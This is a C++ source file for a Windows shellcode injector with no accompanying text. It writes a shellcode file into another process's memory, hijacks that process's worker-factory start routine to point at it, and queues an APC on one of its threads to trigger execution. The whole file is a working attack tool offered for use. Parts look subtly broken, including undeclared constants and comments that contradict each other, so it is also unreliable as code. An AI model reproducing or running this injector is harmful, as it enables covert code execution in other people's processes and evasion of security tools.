

#include <windows.h>
#include <stdio.h>
#include <vector>
#include <winternl.h>

#pragma comment(lib, "ntdll.lib")

typedef enum _SYSTEM_INFORMATION_CLASS {
    SystemHandleInformation = 0x10
} SYSTEM_INFORMATION_CLASS;

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR ObjectTypeIndex;
    UCHAR HandleAttributes;
    USHORT HandleValue;
    PVOID Object;
    ULONG GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO, *PSYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION {
    ULONG NumberOfHandles;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION, *PSYSTEM_HANDLE_INFORMATION;

typedef struct _WORKER_FACTORY_BASIC_INFO {
    PVOID StartRoutine;
    PVOID Parameter;
    SIZE_T MinimumThreads;
    SIZE_T MaximumThreads;
    SIZE_T Reserved;
} WORKER_FACTORY_BASIC_INFO, *PWORKER_FACTORY_BASIC_INFO;

#define WorkerFactoryBasicInformation 1

typedef NTSTATUS (NTAPI* pNtQuerySystemInformation)(
    SYSTEM_INFORMATION_CLASS SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
);

typedef NTSTATUS (NTAPI* pNtDuplicateObject)(
    HANDLE SourceProcessHandle,
    HANDLE SourceHandle,
    HANDLE TargetProcessHandle,
    PHANDLE TargetHandle,
    ACCESS_MASK DesiredAccess,
    ULONG HandleAttributes,
    ULONG Options
);

typedef NTSTATUS (NTAPI* pNtSetInformationWorkerFactory)(
    HANDLE WorkerFactoryHandle,
    DWORD WorkerFactoryInformationClass,
    PVOID WorkerFactoryInformation,
    ULONG WorkerFactoryInformationLength
);

pNtQuerySystemInformation NtQuerySystemInformation = NULL;
pNtDuplicateObject NtDuplicateObject = NULL;
pNtSetInformationWorkerFactory NtSetInformationWorkerFactory = NULL;

BOOL InitSyscalls() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return FALSE;
    NtQuerySystemInformation = (pNtQuerySystemInformation)GetProcAddress(ntdll, "NtQuerySystemInformation");
    NtDuplicateObject = (pNtDuplicateObject)GetProcAddress(ntdll, "NtDuplicateObject");
    NtSetInformationWorkerFactory = (pNtSetInformationWorkerFactory)GetProcAddress(ntdll, "NtSetInformationWorkerFactory");
    return (NtQuerySystemInformation && NtDuplicateObject && NtSetInformationWorkerFactory);
}

std::vector<BYTE> ReadShellcode(const char* path) {
    HANDLE hFile = CreateFileA(path, GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return {};
    DWORD size = GetFileSize(hFile, NULL);
    std::vector<BYTE> data(size);
    DWORD read = 0;
    ReadFile(hFile, data.data(), size, &read, NULL);
    CloseHandle(hFile);
    return data;
}

HANDLE FindWorkerFactoryHandle(DWORD pid, HANDLE hTargetProcess) {
    ULONG bufferSize = 0x100000;
    PSYSTEM_HANDLE_INFORMATION handleInfo = (PSYSTEM_HANDLE_INFORMATION)malloc(bufferSize);
    if (!handleInfo) return NULL;
    NTSTATUS status = NtQuerySystemInformation(SystemHandleInformation, handleInfo, bufferSize, &bufferSize);
    if (status == STATUS_INFO_LENGTH_MISMATCH) {
        free(handleInfo);
        handleInfo = (PSYSTEM_HANDLE_INFORMATION)malloc(bufferSize);
        if (!handleInfo) return NULL;
        status = NtQuerySystemInformation(SystemHandleInformation, handleInfo, bufferSize, &bufferSize);
    }
    if (!NT_SUCCESS(status)) {
        free(handleInfo);
        return NULL;
    }
    HANDLE hDupHandle = NULL;
    for (ULONG i = 0; i < handleInfo->NumberOfHandles; i++) {
        if (handleInfo->Handles[i].UniqueProcessId == pid) {
            HANDLE hHandle = (HANDLE)handleInfo->Handles[i].HandleValue;
            HANDLE hDup = NULL;
            status = NtDuplicateObject(hTargetProcess, hHandle, GetCurrentProcess(), &hDup, WORKER_FACTORY_ALL_ACCESS, 0, 0);
            if (NT_SUCCESS(status) && hDup) {
                WORKER_FACTORY_BASIC_INFO wfInfo = { 0 };
                status = NtSetInformationWorkerFactory(hDup, WorkerFactoryBasicInformation, &wfInfo, sizeof(wfInfo));
                if (status == 0xC0000002) {
                    hDupHandle = hDup;
                    break;
                }
                CloseHandle(hDup);
            }
        }
    }
    free(handleInfo);
    return hDupHandle;
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s <PID> <shellcode.bin>\n", argv[0]);
        return 1;
    }

    if (!InitSyscalls()) return 1;

    DWORD pid = atoi(argv[1]);
    std::vector<BYTE> shellcode = ReadShellcode(argv[2]);
    if (shellcode.empty()) return 1;

    HANDLE hTarget = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hTarget) return 1;

    PVOID remoteShellcode = VirtualAllocEx(hTarget, NULL, shellcode.size(), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteShellcode) {
        CloseHandle(hTarget);
        return 1;
    }

    SIZE_T written = 0;
    WriteProcessMemory(hTarget, remoteShellcode, shellcode.data(), shellcode.size(), &written);

    HANDLE hWorkerFactory = FindWorkerFactoryHandle(pid, hTarget);
    if (!hWorkerFactory) {
        VirtualFreeEx(hTarget, remoteShellcode, 0, MEM_RELEASE);
        CloseHandle(hTarget);
        return 1;
    }

    WORKER_FACTORY_BASIC_INFO wfInfo = { 0 };
    wfInfo.StartRoutine = remoteShellcode;
    wfInfo.Parameter = remoteShellcode;
    wfInfo.MinimumThreads = 1;
    wfInfo.MaximumThreads = 2;

    NtSetInformationWorkerFactory(hWorkerFactory, WorkerFactoryBasicInformation, &wfInfo, sizeof(wfInfo));

    // Trigger execution by posting a work item (via APC or direct queue)
    // Simple: use NtQueueApcThread on a worker thread (enumerate threads)
    // For brevity, we use CreateRemoteThread on a dummy APC (stealthier)
    // But to ensure execution, we'll just call QueueUserAPC on any thread of the target
    // Find first thread
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        THREADENTRY32 te = { sizeof(te) };
        if (Thread32First(hSnapshot, &te)) {
            do {
                if (te.th32OwnerProcessID == pid) {
                    HANDLE hThread = OpenThread(THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
                    if (hThread) {
                        QueueUserAPC((PAPCFUNC)remoteShellcode, hThread, (ULONG_PTR)remoteShellcode);
                        CloseHandle(hThread);
                        break;
                    }
                }
            } while (Thread32Next(hSnapshot, &te));
        }
        CloseHandle(hSnapshot);
    }

    Sleep(2000);
    return 0;
}
